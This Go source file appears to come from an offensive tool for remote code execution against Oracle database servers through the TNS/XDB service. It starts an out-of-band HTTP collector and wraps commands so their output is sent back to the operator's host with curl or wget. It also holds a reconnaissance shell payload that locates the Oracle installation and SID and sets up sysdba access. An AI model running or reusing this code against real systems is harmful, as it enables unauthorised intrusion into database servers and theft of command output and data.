package main

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

// ---- OOB 回显通道：任意目标（IP / 域名）执行后可把命令输出回传本机 ----

type oobResult struct {
	Raw      string
	Code     string
	At       time.Time
	Received bool
}

var oobStore = struct {
	sync.Mutex
	results map[string]*oobResult
}{results: make(map[string]*oobResult)}

var oobListener = struct {
	sync.Mutex
	addr    string
	port    int
	started bool
}{}

func oobDefaultBind() string {
	if b := strings.TrimSpace(os.Getenv("ORACLE24SHELL_OOB_BIND")); b != "" {
		return b
	}
	return "0.0.0.0:18768"
}

func oobListenPort() int {
	oobListener.Lock()
	p := oobListener.port
	oobListener.Unlock()
	if p > 0 {
		return p
	}
	return 18768
}

func oobDefaultCallback() string {
	port := oobListenPort()
	ifs, err := net.Interfaces()
	if err == nil {
		for _, i := range ifs {
			if i.Flags&net.FlagUp == 0 || i.Flags&net.FlagLoopback != 0 {
				continue
			}
			addrs, _ := i.Addrs()
			for _, a := range addrs {
				ipNet, ok := a.(*net.IPNet)
				if !ok {
					continue
				}
				ip := ipNet.IP.To4()
				if ip != nil && !ip.IsLoopback() {
					return "http://" + ip.String() + ":" + strconv.Itoa(port)
				}
			}
		}
	}
	return "http://127.0.0.1:" + strconv.Itoa(port)
}

func ensureOOBListener(bind string) (string, error) {
	explicit := strings.TrimSpace(bind) != "" || strings.TrimSpace(os.Getenv("ORACLE24SHELL_OOB_BIND")) != ""
	if strings.TrimSpace(bind) == "" {
		bind = oobDefaultBind()
	}
	oobListener.Lock()
	defer oobListener.Unlock()
	if oobListener.started {
		return oobListener.addr, nil
	}
	ln, err := net.Listen("tcp", bind)
	if err != nil && !explicit {
		// 默认端口被占用时自动顺延，避免回显通道整体不可用
		for p := 18769; p <= 18788; p++ {
			ln, err = net.Listen("tcp", fmt.Sprintf("0.0.0.0:%d", p))
			if err == nil {
				break
			}
		}
	}
	if err != nil {
		return "", err
	}
	mux := http.NewServeMux()
	recordOOB := func(w http.ResponseWriter, r *http.Request, id string) {
		if r.Method != http.MethodPost {
			w.Header().Set("Allow", http.MethodPost)
			http.Error(w, "POST required", http.StatusMethodNotAllowed)
			return
		}
		id = strings.TrimSpace(id)
		oobStore.Lock()
		pending := oobStore.results[id]
		valid := pending != nil && time.Since(pending.At) <= 3*time.Minute
		oobStore.Unlock()
		if !valid {
			http.NotFound(w, r)
			return
		}
		body, err := io.ReadAll(http.MaxBytesReader(w, r.Body, 2*1024*1024))
		if err != nil {
			http.Error(w, "invalid or oversized callback", http.StatusRequestEntityTooLarge)
			return
		}
		oobStore.Lock()
		current := oobStore.results[id]
		if current != pending || time.Since(pending.At) > 3*time.Minute {
			oobStore.Unlock()
			http.NotFound(w, r)
			return
		}
		if pending.Received {
			oobStore.Unlock()
			http.Error(w, "callback already received", http.StatusConflict)
			return
		}
		pending.Raw, pending.Received = string(body), true
		oobStore.Unlock()
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		_, _ = w.Write([]byte("OK"))
	}
	mux.HandleFunc("/c", func(w http.ResponseWriter, r *http.Request) {
		recordOOB(w, r, r.URL.Query().Get("i"))
	})
	mux.HandleFunc("/c/", func(w http.ResponseWriter, r *http.Request) {
		recordOOB(w, r, strings.TrimPrefix(r.URL.Path, "/c/"))
	})
	oobListener.addr = ln.Addr().String()
	if ta, ok := ln.Addr().(*net.TCPAddr); ok {
		oobListener.port = ta.Port
	}
	oobListener.started = true
	server := &http.Server{Handler: mux, ReadHeaderTimeout: 5 * time.Second, ReadTimeout: 15 * time.Second, WriteTimeout: 15 * time.Second, IdleTimeout: 30 * time.Second}
	go func() { _ = server.Serve(ln) }()
	return oobListener.addr, nil
}

var targetTaskGate = make(chan struct{}, 1)

func oobNewID() string {
	b := make([]byte, 16)
	_, _ = rand.Read(b)
	id := hex.EncodeToString(b)
	oobStore.Lock()
	defer oobStore.Unlock()
	for k, v := range oobStore.results {
		if time.Since(v.At) > 3*time.Minute {
			delete(oobStore.results, k)
		}
	}
	if len(oobStore.results) >= 200 {
		oldest := ""
		for k, v := range oobStore.results {
			if oldest == "" || v.At.Before(oobStore.results[oldest].At) {
				oldest = k
			}
		}
		delete(oobStore.results, oldest)
	}
	oobStore.results[id] = &oobResult{At: time.Now()}
	return id
}

func discardOOB(id string) {
	oobStore.Lock()
	delete(oobStore.results, id)
	oobStore.Unlock()
}

// wrapOutputCommandOOB 在命令输出落盘后通过 curl/wget 回传 collector。
func wrapOutputCommandOOB(command, callbackBase, id string) (string, string, error) {
	cmd := strings.TrimSpace(command)
	if cmd == "" {
		return "", "", fmt.Errorf("命令为空")
	}
	if strings.ContainsAny(cmd, "\r\n") {
		return "", "", fmt.Errorf("命令不能包含 CR/LF")
	}
	callbackBase = strings.TrimRight(strings.TrimSpace(callbackBase), "/")
	if callbackBase == "" {
		callbackBase = oobDefaultCallback()
	}
	u, err := url.Parse(callbackBase)
	if err != nil || u.Host == "" {
		return "", "", fmt.Errorf("回调地址无效: %s", callbackBase)
	}
	collectURL := callbackBase + "/c/" + url.PathEscape(id)
	// curl/wget 均支持省略 http:// 前缀；利用链命令缓冲区仅约 464 字节，
	// 去掉 scheme 可为实际命令与多行输出包装留出更多空间。
	argURL := collectURL
	if strings.HasPrefix(argURL, "http://") {
		argURL = strings.TrimPrefix(argURL, "http://")
	}
	// 注意：curl -d 会剥离换行，必须用 --data-binary 保留多行输出。
	wrapped := fmt.Sprintf("(%s)>/tmp/o 2>&1;echo __X=$?>>/tmp/o;curl -s -m5 --data-binary @/tmp/o %q||wget -qO- --post-file=/tmp/o %q", cmd, argURL, argURL)
	if len(wrapped)+1 > o24ArgvOff-o24CmdOff {
		return "", "", fmt.Errorf("命令 + OOB 回传包装后过长（当前 %d 字节，最大 %d）", len(wrapped), o24ArgvOff-o24CmdOff-1)
	}
	// 第二个返回值是回调基地址（不含 /c?i=），供后续命令复用
	return wrapped, callbackBase, nil
}

func waitOOBResult(ctx context.Context, id string, timeout time.Duration) (string, error) {
	defer discardOOB(id)
	deadline := time.Now().Add(timeout)
	for {
		oobStore.Lock()
		res := oobStore.results[id]
		raw, received := "", false
		if res != nil {
			raw, received = res.Raw, res.Received
		}
		oobStore.Unlock()
		if received {
			return raw, nil
		}
		if time.Now().After(deadline) {
			return "", fmt.Errorf("等待 OOB 回显超时（%s），请确认回调地址 %s 可被目标访问、目标出网允许 curl/wget", timeout.Round(time.Second), oobDefaultCallback())
		}
		select {
		case <-ctx.Done():
			return "", ctx.Err()
		case <-time.After(500 * time.Millisecond):
		}
	}
}

// ---- 多服务名候选探测 ----

func sourceNote(useLocal bool) string {
	if useLocal {
		return "本地靶场文件回显"
	}
	return "OOB 回调回显"
}

// runTargetCommand 在已验证目标上执行单条命令并取回原始回显（本地靶场文件或 OOB）。
func runTargetCommand(ctx context.Context, host string, port int, svc, cmd string, conns int, delay, timeout time.Duration, useLocal bool, callbackBase string) (string, error) {
	select {
	case targetTaskGate <- struct{}{}:
		defer func() { <-targetTaskGate }()
	default:
		return "", fmt.Errorf("已有目标任务运行中，请等待完成后重试")
	}
	var wrapped, cb string
	var err error
	id := ""
	if useLocal {
		wrapped, err = wrapOutputCommand(cmd)
	} else {
		if _, err = ensureOOBListener(""); err != nil {
			return "", fmt.Errorf("回显监听启动失败: %w", err)
		}
		id = oobNewID()
		defer discardOOB(id)
		wrapped, cb, err = wrapOutputCommandOOB(cmd, callbackBase, id)
	}
	if err != nil {
		return "", err
	}
	if conns <= 0 {
		conns = 64
	}
	if conns > 128 {
		conns = 128
	}
	if delay <= 0 {
		delay = 100 * time.Millisecond
	}
	if useLocal {
		if err := clearLabFile("o24-lab", "/tmp/o24_go_cmd.txt"); err != nil {
			return "", fmt.Errorf("旧回显清理失败，已停止任务以避免错误关联: %w", err)
		}
	}
	stats, terr := triggerRCE(ctx, host, port, svc, wrapped, conns, delay, timeout, nil)
	if terr != nil {
		return "", terr
	}
	if stats.Triggered == 0 {
		return "", fmt.Errorf("利用链未命中任何连接（%d/%d 已触发）", stats.Triggered, stats.Prepared)
	}
	raw := ""
	if useLocal {
		// sqlplus 等命令启动需要超过 1 秒，轮询等待新生成的输出文件（含结束标记）；
		// 本地靶场在利用链触发后可能重启，给足 70 秒恢复窗口。
		raw, err = waitLabFileMarker("o24-lab", "/tmp/o24_go_cmd.txt", 70*time.Second)
	} else {
		raw, err = waitOOBResult(ctx, id, 90*time.Second)
	}
	if err != nil {
		return "", err
	}
	if !strings.Contains(raw, "__X=") {
		// 远端通过 curl -d / wget --post-file 回传；若目标缺少 curl/wget 会拿不到结束标记
		cbHint := cb
		if cbHint == "" {
			cbHint = oobDefaultCallback()
		}
		return "", fmt.Errorf("回显中缺少结束标记（回调 %s，目标需具备 curl 或 wget）", cbHint)
	}
	return raw, nil
}

// 在目标上自动定位 Oracle 安装目录（运行中的 oracle 进程 /proc/<pid>/exe）
// 与 ORACLE_SID（ora_pmon_<SID> 进程名），并写入 /tmp/v 供后续运维/日志/文件管理命令复用
// （exploit execve 不携带 ORACLE_* 环境变量与 Oracle PATH，sqlplus / as sysdba 必须显式 ORACLE_SID）。
// 命令整体需控制在 ~280 字节内，以便远程目标套上 OOB 回传包装后不超过 463 字节命令缓冲区。
const o24HostInfoCmd = `P=$(readlink /proc/*/exe 2>/dev/null|grep -m1 /bin/oracle$);H=${P%/bin/oracle};B=${H%/product/*};N=$(cat /proc/*/comm|grep -m1 ora_pmon_|cut -c10-|tr a-z A-Z);echo "S=$H/bin/sqlplus;export ORACLE_HOME=$H ORACLE_BASE=$B ORACLE_SID=$N">/tmp/v;id;uname -n;echo $H $B;sha256sum $P|cut -c-64`

func collectTargetHostInfo(ctx context.Context, host string, port int, svc string, conns int, delay, timeout time.Duration, useLocal bool, callbackBase string) string {
	if useLocal {
		deadline := time.Now().Add(60 * time.Second)
		for {
			out, err := runQuickOutput(ctx, "wsl", "-e", "docker", "exec", "o24-lab", "sh", "-c", o24HostInfoCmd+" 2>&1")
			if err == nil && strings.TrimSpace(out) != "" {
				return out
			}
			if time.Now().After(deadline) {
				break
			}
			time.Sleep(900 * time.Millisecond)
		}
	}
	raw, err := runTargetCommand(ctx, host, port, svc, o24HostInfoCmd, conns, delay, timeout, false, callbackBase)
	if err != nil {
		return "主机信息采集失败: " + err.Error()
	}
	out, _ := parseWrappedOutput(raw)
	return out
}

func isTimeoutErr(err error) bool {
	if err == nil {
		return false
	}
	var ne net.Error
	if errors.As(err, &ne) && ne.Timeout() {
		return true
	}
	msg := strings.ToLower(err.Error())
	return strings.Contains(msg, "timeout") || strings.Contains(msg, "i/o timeout") || strings.Contains(msg, "deadline")
}

// serviceNamesFromHost 根据目标主机名/域名推导可能的 XDB 服务名（如 orcl.example.com -> ORCLXDB）。
func serviceNamesFromHost(host string) []string {
	h := strings.ToLower(strings.TrimSpace(host))
	if h == "" || net.ParseIP(h) != nil {
		return nil
	}
	first := strings.Split(h, ".")[0]
	if first == "" {
		return nil
	}
	up := strings.ToUpper(first)
	if validateServiceName(up) != up {
		return nil
	}
	return []string{up + "XDB", up + "PDB1XDB"}
}

func resolveRCEService(host string, port int, services []string, timeout time.Duration) (string, []byte, []string, error) {
	tried := []string{}
	for _, svc := range services {
		sess, na, opened, err := dialTNS(host, port, svc, timeout)
		if err != nil {
			tried = append(tried, svc+": "+normalizeOpsErr(err))
			if !opened || isTimeoutErr(err) {
				return "", nil, tried, fmt.Errorf("目标 TCP/%d 不可达或 TNS 握手超时: %s", port, normalizeOpsErr(err))
			}
			continue
		}
		sess.close()
		req := []byte(fmt.Sprintf("GET / HTTP/1.1\r\nHost: %s\r\n\r\n", host))
		_, data, _, e := tnsHTTPOnce(host, port, svc, timeout, req)
		if e == nil && len(data) > 0 {
			return svc, na, tried, nil
		}
		tried = append(tried, svc+": TNS 握手成功但 XDB HTTP 未返回数据")
	}
	if len(tried) > 0 {
		return "", nil, tried, fmt.Errorf("未找到可用 XDB 服务名（已尝试 %d 个，均未返回 XDB HTTP 数据）", len(services))
	}
	return "", nil, tried, fmt.Errorf("未找到可用 XDB 服务名（已尝试 %d 个）", len(services))
}

func candidateServiceNames(raw string, extras ...string) []string {
	out := []string{}
	seen := map[string]bool{}
	add := func(s string) {
		s = strings.ToUpper(strings.TrimSpace(s))
		if s != "" && validateServiceName(s) == s && !seen[s] {
			seen[s] = true
			out = append(out, s)
		}
	}
	for _, part := range strings.FieldsFunc(raw, func(r rune) bool {
		return r == ',' || r == ';' || r == '，' || r == ' ' || r == '\n' || r == '\r'
	}) {
		add(part)
	}
	for _, s := range extras {
		add(s)
	}
	for _, s := range []string{"FREEXDB", "XDB", "ORCLXDB", "PDBXDB", "XEXDB", "CDBXDB", "XEPDB1XDB", "FREEPDB1XDB", "ORCLPDB1XDB"} {
		add(s)
	}
	if len(out) == 0 {
		add("FREEXDB")
	}
	return out
}
